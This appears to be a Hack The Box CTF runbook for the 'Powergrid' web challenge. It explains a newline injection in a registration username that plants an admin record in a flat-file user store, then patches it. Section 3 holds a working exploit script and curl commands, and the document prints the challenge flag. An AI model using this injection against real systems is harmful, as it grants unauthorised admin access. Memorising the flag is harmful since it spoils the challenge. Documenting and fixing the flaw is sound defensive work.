# Powergrid :  RUNBOOK.md

## Challenge Overview

| Item | Value |
|------|-------|
| Name | Powergrid |
| Platform / category | Hack The Box :  Web, Easy (260 XP) |
| Target | `http://154.57.164.66:43261/challenge` (app); `/` is the in-browser source editor |
| Flag | `HTB{l3g4cy_db_w1th_crlf_2_pr1v_3sc4l4t10n}` |
| Root cause | Newline (`\n`) injection in the registration `username` → extra row in the line-based `users.txt` → `admin` role |
| Success criterion | Patch the vulnerability; `GET /api/verify` returns the flag |

No source zip is required. The editor on `/` exposes every application source file through
`GET /api/file?path=<relative/path>`, so the code can be reviewed and modified directly.

---

## 1. Target Layout

- **`/`** :  "HTB Editor" SPA: file explorer, Monaco editor (auto-save over Socket.IO), Restart, Verify.
- **`/challenge`** :  the actual PowerGrid app: Express + `express-session`, serving the login/register page, operator dashboard, and admin panel.
- **`/api/*`** :  challenge API used by the app (`/challenge/api/auth/*`) and by the editor (`/api/file`, `/api/directory`, `/api/create-file`, `/api/delete`, `/api/rename`, `/api/restart`, `/api/verify`).

Files visible in the editor:

```
index.js                  Express bootstrap, mounts /challenge/api/auth and /challenge views
package.json              express ^4.18.2, express-session ^1.17.3
routes/auth.js            /login, /register, /logout, /user
routes/views.js           / and /dashboard (serves admin.html when session.role === 'admin')
utils/db.js               users.txt read/write, SHA-256 password hashing, addUser()
users.txt                 pipe-delimited user store: username|sha256(password)|role
templates/                index.html, dashboard.html, admin.html
public/js|public/css      frontend assets
```

`users.txt` format (one record per line, `|` delimited, exactly 3 fields):

```
username|sha256(password)|role
```

`readUsers()` splits the file on `\n`, then each line on `|`, and keeps only lines with
exactly 3 fields. `authenticateUser()` recomputes `sha256(password)` and compares it to the
stored hash; the role comes from the same record. `/dashboard` serves `admin.html` only when
the session role is `admin`.

---

## 2. Baseline Recon

```bash
B=http://154.57.164.66:43261

# File inventory (editor API)
curl -s "$B/api/directory" | python3 -m json.tool

# Read the interesting files
curl -s "$B/api/file?path=routes/auth.js"
curl -s "$B/api/file?path=utils/db.js"
curl -s "$B/api/file?path=users.txt"
```

Baseline behavior on an unpatched instance:

```bash
# Normal registration works
curl -s -X POST "$B/challenge/api/auth/register" \
  -H 'Content-Type: application/json' \
  -d '{"username":"baseline01","password":"Baseline1!"}'
# {"success":true,"message":"Registration successful"}
```

---

## 3. Reproduce the Vulnerability (unpatched instance)

### 3.1 Why it works

`POST /challenge/api/auth/register` passes the raw `username` to `addUser()`, which appends:

```
${username}|${sha256(password)}|${role}
```

to `users.txt` without sanitizing newlines. A username containing `\n` therefore ends the
current record and starts a new one. The suffix appended by `addUser()` lands on the last
line, so the payload below yields two valid records:

```
poc|<sha256(PocPass1!)>|admin
poc|<sha256(PocPass1!)>|operator
```

Because `readUsers()` returns records in file order and `authenticateUser()` takes the first
match for the username, the first line (`admin`) wins the login.

### 3.2 Exploit request

```bash
python3 - <<'PY'
import hashlib, json, urllib.request

pw = "PocPass1!"
username = "poc|%s|admin\npoc" % hashlib.sha256(pw.encode()).hexdigest()
req = urllib.request.Request(
    "http://154.57.164.66:43261/challenge/api/auth/register",
    data=json.dumps({"username": username, "password": pw}).encode(),
    headers={"Content-Type": "application/json"},
    method="POST",
)
print(urllib.request.urlopen(req, timeout=10).read().decode())
PY
```

Expected on an unpatched instance:

```
{"success":true,"message":"Registration successful"}
```

The injected lines in `users.txt` are then:

```
poc|55bca3782daf4978cd7669d166a347119252fbf9f04f73dd62eaa9b377126050|admin
poc|55bca3782daf4978cd7669d166a347119252fbf9f04f73dd62eaa9b377126050|operator
```

### 3.3 Confirm admin access

```bash
curl -s -c cj.txt -X POST "$B/challenge/api/auth/login" \
  -H 'Content-Type: application/json' \
  -d '{"username":"poc","password":"PocPass1!"}'
# {"success":true,...,"user":{"username":"poc","role":"admin"}}

curl -s -b cj.txt "$B/challenge/dashboard" | grep -o 'ADMINISTRATOR CONTROL CENTER'
# ADMINISTRATOR CONTROL CENTER
```

Use a unique username per attempt if the live `users.txt` already contains a `poc` account
(the login resolves the first matching record). The included solver uses a random suffix for
this reason.

---

## 4. Apply the Fix

### 4.1 Patch summary

**`routes/auth.js`** :  allowlist the username at the trust boundary (login and register):

```js
const USERNAME_PATTERN = /^[A-Za-z0-9._-]{1,64}$/;

function isValidUsername(username) {
    return typeof username === 'string' && USERNAME_PATTERN.test(username);
}
```

```js
if (!isValidUsername(username)) {
    return res.status(400).json({ success: false, error: 'Invalid username' });
}
```

**`utils/db.js`** :  defense in depth in the write path (`addUser`):

```js
if (typeof username !== 'string' || /[\r\n|]/.test(username) || username.length > 64) {
    return false;
}
```

The full patched sources are in `patch/auth.patched.js` and `patch/db.patched.js`.

### 4.2 Apply (editor or HTTP)

**Editor UI:** open `routes/auth.js` and `utils/db.js`, apply the changes, wait for the
Socket.IO auto-save, then click **Restart** and **Verify**.

**HTTP (delete + create; `create-file` refuses to overwrite):**

```bash
python3 - <<'PY'
import json, pathlib, urllib.request, urllib.error

BASE = "http://154.57.164.66:43261/api"

def call(method, path, payload=None):
    data = json.dumps(payload).encode() if payload is not None else None
    req = urllib.request.Request(BASE + path, data=data, method=method)
    if data is not None:
        req.add_header("Content-Type", "application/json")
    try:
        with urllib.request.urlopen(req, timeout=30) as resp:
            return resp.status, resp.read().decode()
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode()

for remote, local in [
    ("routes/auth.js", "patch/auth.patched.js"),
    ("utils/db.js", "patch/db.patched.js"),
]:
    call("DELETE", "/delete", {"path": remote})
    status, body = call("POST", "/create-file", {
        "path": remote,
        "content": pathlib.Path(local).read_text(),
    })
    print(remote, status, body.strip()[:120])
PY
```

Easiest reliable path: run `python3 poc_powergrid.py` (it reads `patch/*.js`, uploads them,
restarts, verifies, and runs the regression check).

### 4.3 Restart and verify

```bash
curl -s -X POST "$B/api/restart"     # {"message":"Server Restarted!"}
sleep 6
curl -s "$B/api/verify"
# {"flag":"HTB{l3g4cy_db_w1th_crlf_2_pr1v_3sc4l4t10n}"}
```

Sessions are in-memory, so a restart logs everyone out; files persist (verified).

---

## 5. Verification Checklist

| # | Check | Expected | Result |
|---|-------|----------|--------|
| 1 | Pre-patch `GET /api/verify` | `400 {"error":"Application vulnerability is not patched."}` | Confirmed |
| 2 | Pre-patch injection register | `200 {"success":true,...}` | Confirmed |
| 3 | Pre-patch login as injected user | `200`, `"role":"admin"` | Confirmed |
| 4 | Pre-patch `GET /challenge/dashboard` with admin cookie | `200`, admin panel | Confirmed |
| 5 | Patch applied (markers in `auth.js`/`db.js`) | `USERNAME_PATTERN` / `Defense in depth` present | Confirmed |
| 6 | Post-patch `GET /api/verify` | `200 {"flag":"HTB{...}"}` | Confirmed |
| 7 | Post-patch injection register | `400 {"success":false,"error":"Invalid username"}` | Confirmed |
| 8 | Post-patch normal registration | `200 {"success":true,...}` | Confirmed |

Automated end-to-end: `python3 poc_powergrid.py` → exit code `0`, prints the flag and
`[+] Regression passed`.

---

## 6. Troubleshooting

- **`/api/verify` still returns 400** :  the patch is not live. Check for the markers in the
  served files (`/api/file?path=routes/auth.js`), then `POST /api/restart` and wait ~6 s.
- **`create-file` returns "File already exists"** :  the editor API does not overwrite; delete
  the path first (the script does this).
- **Normal signup suddenly returns `Invalid username`** :  the allowlist is deliberately strict
  (`A-Z a-z 0-9 . _ -`, 1–64 chars). If the app legitimately needs other characters, tighten
  the injection defenses elsewhere rather than loosening the newline/pipe rejection.
- **Dashboard shows the operator page after login** :  the session resolved an operator record
  (e.g. a pre-existing account with the same username). Use a fresh username or inspect
  `users.txt` ordering.
- **Restart seems to lose changes** :  it restarts the app process, not the container; file
  edits persist. If the container is rebuilt from the original image, reapply the patch.
- **Exploit phase reports "unexpected result"** :  confirm you are hitting `/challenge/dashboard`
  (not the editor root, which returns the SPA `index.html`).

---

## 7. Flag and Artifacts

- Flag: `HTB{l3g4cy_db_w1th_crlf_2_pr1v_3sc4l4t10n}`
- `poc_powergrid.py` :  auto-detecting exploit/patch/verify/regression solver
- `patch/auth.patched.js`, `patch/db.patched.js` :  exact patched sources
- `RUNBOOK.md`, `EXECUTIVE_REPORT.md`, `WRITEUP.md`, `POC.md` :  this deliverable set

The target was left patched; `/api/verify` returns the flag and the injection returns `400`.